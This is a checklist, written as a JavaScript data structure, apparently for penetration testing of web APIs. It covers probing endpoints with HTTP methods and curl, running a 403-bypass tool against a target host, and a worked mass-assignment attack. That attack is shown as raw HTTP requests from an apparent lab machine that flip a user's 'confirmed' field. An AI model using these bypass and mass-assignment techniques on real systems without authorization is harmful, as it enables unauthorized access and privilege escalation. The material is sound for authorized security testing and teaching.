checklist["web_api_check"] = [
    {
        chapter: "1. Endpoint & request behaviour",
        checks: [
            {
                title: "HTTP status codes",
                description: "Use status codes and error bodies to find existing endpoints and parameters.",
                code: `# 1. Compare responses of existing vs non-existing endpoints
# 404 Not Found - worth a closer look when:

# - the 404 page is custom made (returned by the API instead of the web server)
# - a 404 with a (JSON) body can reveal the framework or routes

# 405 Method Not Allowed:
# the endpoint exists: try other methods

# Note: 400/401/403 also mean it exists; a 400 often names the parameter
`,
                code_language: synt_bash,
            },
            {
                title: "HTTP methods",
                description: "Try every HTTP method per endpoint (OWASP API5:2023).",
                code: `# 1. Send every HTTP method to each discovered API endpoint:
# GET, POST, PUT, DELETE, PATCH, OPTIONS, HEAD, TRACE

# 2. Compare status and body per method (OPTIONS -> Allow header)

# 3. Look for unexpected behaviour, such as:
# - Sensitive data in the response
# - Actions without proper authorization (e.g. PUT/DELETE as anonymous)
# - Method not allowed (405) on one method but a different error on another`,
                code_language: synt_bash,
            },
            {
                title: "Parameter placement (URL, body, JSON, header)",
                description: "Send a parameter via URL, form, JSON and header - APIs often accept more formats.",
                code: `# 1. Send the parameter in each way and compare the responses
# 1a. Query string parameter in the URL
curl -X GET "http://{{RHOST}}/api/v1/users?search=test"

# 1b. Form-encoded parameter in the body
curl -X POST "http://{{RHOST}}/api/v1/users" -d "search=test"

# 1c. JSON body
curl -X POST "http://{{RHOST}}/api/v1/users" -H "Content-Type: application/json" -d '{"search": "test"}'

# 1d. Request header
curl -X GET "http://{{RHOST}}/api/v1/users" -H "search: test"
`,
                code_language: synt_bash,
            },
        ]
    },
    {
        chapter: "2. Authorization bypass (OWASP API Top 10)",
        checks: [
            {
                title: "403-bypass (API)",
                description: "Bypass a 403 with header, path and method tricks (4-ZERO-3).",
                code: `# 1. Run the header-based bypass techniques against the forbidden endpoint (replace /logs). Reference: https://github.com/0xrisec/4-ZERO-3/
403-bypass.sh -u http://{{RHOST}}/logs --header | tee 403_bypass_header.txt

# 2. If that fails, run all known techniques
403-bypass.sh -u http://{{RHOST}}/logs --exploit | tee 403_bypass_exploit.txt

# 3. Look for a different status code or length than the 403
# > filter on status, e.g.: 400, 200, 403, 404
# > then filter on length, e.g.:
cat 403_bypass_header.txt 403_bypass_exploit.txt | grep "404" | cut -d "," -f 2 | cut -d ":" -f 2 | sort
`,
                code_language: synt_bash,
            },
            {
                title: "Mass assignment (API)",
                description: "Add fields like role/isAdmin to a request - are they stored? (OWASP API3:2023)",
                code: `# 1. Which fields does the response return? (confirmed, role, isAdmin)
# Example (PG 'Boolean'): changing the e-mail returns the full user

# 1a. Original request (change e-mail address)
POST /settings/email HTTP/1.1
Host: 192.168.124.231
.....

_method=patch&authenticity_token=uSUVZh6NUAqbJaLnpURJ_QO1vMvLDZsrb3HggiJDM67WuCnbNqwL-KSykEvODYbbNTGOXdwVHAIJbAK3RdPGAA&user%5Bemail%5D=test%40test.nl&commit=Change%20email

# 1b. JSON response, containing the 'confirmed' field
{
    "email": "test@test.nl",
    "id": 1,
    "username": "test",
    "confirmed": false, # < original value
    "created_at": "2025-10-27T17:39:41.784Z",
    "updated_at": "2025-10-27T17:39:41.784Z"
}

# 2a. Resend with an extra field: user%5Bconfirmed%5D=true
POST /settings/email HTTP/1.1
Host: 192.168.124.231
.....

_method=patch&authenticity_token=uSUVZh6NUAqbJaLnpURJ_QO1vMvLDZsrb3HggiJDM67WuCnbNqwL-KSykEvODYbbNTGOXdwVHAIJbAK3RdPGAA&user%5Bemail%5D=test%40test.nl&commit=Change%20email&user%5Bconfirmed%5D=true

# 2b. 'confirmed' is now true: vulnerable to mass assignment
{
    "email": "test@test.nl",
    "confirmed": true, # < updated value
    "id": 1,
    "username": "test",
    "created_at": "2025-10-27T17:39:41.784Z",
    "updated_at": "2025-10-27T17:46:57.202Z"
}
`,
                code_language: synt_bash,
            },
        ]
    }
]

// hard skills, proof or hardskills and someone to look at them